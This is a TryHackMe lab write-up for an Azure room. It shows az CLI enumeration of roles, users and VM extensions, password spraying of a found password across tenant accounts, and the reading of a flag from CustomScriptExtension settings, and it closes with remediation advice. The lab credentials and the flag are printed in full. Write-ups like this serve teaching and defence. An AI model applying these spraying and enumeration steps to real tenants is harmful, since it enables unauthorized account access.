---
tags:
  - CTF
  - TryHackMe
  - writeup
  - azure
  - cloud
  - enumeration
  - pentest
  - rbac
difficulty: Medium
platform: TryHackMe
date: 2026-03-19
status: Pwned ✅
flags:
  flag: THM{c298c62a-c296-4d23-a32c-70d2e49a85b8}
---

# Azure Tapper — TryHackMe

## Summary
Given a single compromised password and a username for an Azure tenant. No knowledge of permissions or accessible resources. Goal: find the attack path and go as far as possible.

**Credentials provided:**
| Item | Value |
|---|---|
| Username | `usr-03194747@201618.onmicrosoft.com` |
| Password | `y$8x#a9W1V,S$1gL` |
| TAP | `56-dsgs8e5jar-=w` |
| Found password | `D3l4w4r3R1v3r$#@!` |
| Target VM | `tyler@10.0.0.4` |
| Tenant | `201618.onmicrosoft.com` |

---

## Recon & Enumeration

### Step 1 — Azure CLI Login
```bash
az login -u usr-03194747@201618.onmicrosoft.com -p 'y$8x#a9W1V,S$1gL'
```

Successful. Subscription name: **Az-Subs-Tapper**
```json
{
  "name": "Az-Subs-Tapper",
  "tenantId": "a5e3d499-5220-48cf-b044-d2502184fd52"
}
```

### Step 2 — Role Enumeration
```bash
az role assignment list --all \
  --assignee $(az ad signed-in-user show --query id -o tsv) -o table
```

**Result:** `Reader` on `/subscriptions/.../resourceGroups/rg-03194747`

Low privilege but enough to enumerate everything in the resource group.

> [!note] Reader is Not Read-Only
> Azure Reader role can see VM extension settings, deployment templates, and automation runbooks. These frequently contain hardcoded secrets, SAS tokens, and connection strings in plaintext.

### Step 3 — Resource Enumeration
```bash
az resource list -o table
```

**Key resources found:**
| Name | Type |
|---|---|
| VM1 | Microsoft.Compute/virtualMachines |
| VM1VNET | Microsoft.Network/virtualNetworks |
| VM1VMNic | Microsoft.Network/networkInterfaces |
| VM1/AADSSHLoginForLinux | VM Extension |
| VM1/CustomScriptExtension | VM Extension |

### Step 4 — User Enumeration
```bash
az ad user list -o table --query "[].{UPN:userPrincipalName, Name:displayName}"
```

**Notable accounts:**
| UPN | Name |
|---|---|
| goo@201618.onmicrosoft.com | Goo |
| gumby@201618.onmicrosoft.com | Gumby |
| pokey@201618.onmicrosoft.com | Pokey |

### Step 5 — RBAC — All Role Assignments
```bash
az role assignment list --all -o table \
  --query "[].{Principal:principalName, Role:roleDefinitionName, Scope:scope}"
```

**Key findings:**
| Principal | Role |
|---|---|
| usr-03194747 | Reader — rg-03194747 |
| goo | Network Contributor — rg-03194747 |
| pokey | Virtual Machine Data Access Administrator — rg-03194747 |

### Step 6 — Password Spray Named Accounts

> [!tip] Password Spray Named Accounts
> When you find a password and a list of tenant users, always try the password against all accounts. Azure AD won't lock out on a few attempts per account, and password reuse across named accounts is common.

Tested `D3l4w4r3R1v3r$#@!` against goo, gumby, pokey:

| Account | Result |
|---|---|
| goo | Invalid credentials |
| gumby | **Valid — no subscription access** |
| pokey | Invalid credentials |

### Step 7 — Gumby Graph Enumeration
```bash
az login -u gumby@201618.onmicrosoft.com \
         -p 'D3l4w4r3R1v3r$#@!' \
         --allow-no-subscriptions
```

Discovered one group: **ChosenOnes** (`15313fc3-99e3-4b3e-b20b-87b5f3056aaa`)  
Members: Gumby, Pokey, Goo — no elevated directory roles assigned to the group itself.

---

## Attack Path — Flag Discovery

### Step 8 — VM Extension Enumeration

Switched back to `usr-03194747` (Reader). Enumerated VM extensions:
```bash
az vm extension show \
  --resource-group rg-03194747 \
  --vm-name VM1 \
  --name CustomScriptExtension \
  -o json
```

> [!important] CustomScriptExtension Exposes Secrets
> The `commandToExecute` field in CustomScriptExtension settings is readable by anyone with Reader or higher. Never pass secrets through this field -- use Key Vault references or managed identity instead.

**Result -- flag in plaintext inside `commandToExecute`:**
```json
{
  "settings": {
    "commandToExecute": "bash -c \"echo 'THM{c298c62a-c296-4d23-a32c-70d2e49a85b8}' > /tmp/flag.txt\""
  }
}
```

---

## Attack Path Summary
```
Compromised password
    ↓
az login → Reader on rg-03194747
    ↓
az resource list → VM1 + extensions visible
    ↓
az vm extension show CustomScriptExtension
    ↓
commandToExecute exposes flag in plaintext
    ↓
THM{c298c62a-c296-4d23-a32c-70d2e49a85b8}
```

---

## Additional Attack Surface Identified (Not Required for Flag)

- **Gumby** — valid creds, tenant-level Graph read, ChosenOnes member
- **Pokey** — `VM Data Access Administrator` → could generate SSH certs for VM1 if password found
- **VM1 managed identity** — SystemAssigned principal `e28bae54-...` — potential pivot if roles assigned
- **AADSSHLoginForLinux** — AAD-brokered SSH available to accounts with correct VM login role
- **tapper SP** — OAuth app with Postman callback URL, possible token capture vector

---

## Vulnerability / Misconfiguration

**Reader RBAC exposes sensitive deployment data**

`CustomScriptExtension` `commandToExecute` is readable by anyone with Reader or higher on the resource group. In production environments this field frequently contains:
- Hardcoded passwords
- Storage SAS tokens
- API keys
- Database connection strings

**Remediation:** Never pass secrets via CustomScriptExtension settings. Use Key Vault references or managed identity token exchange for sensitive values during VM provisioning.

---


---

## Lessons Learned

**Cloud enumeration** — start with identity and permissions. Even Reader access can reveal sensitive configurations and attack paths.

## Tools Used

- Azure CLI (`az`) 2.84.0
- Kali Linux

## Tags

`#azure` `#cloud` `#rbac` `#enumeration` `#ctf` `#thm` `#pentest`

---

*TryHackMe — Azure Tapper | Pwned*
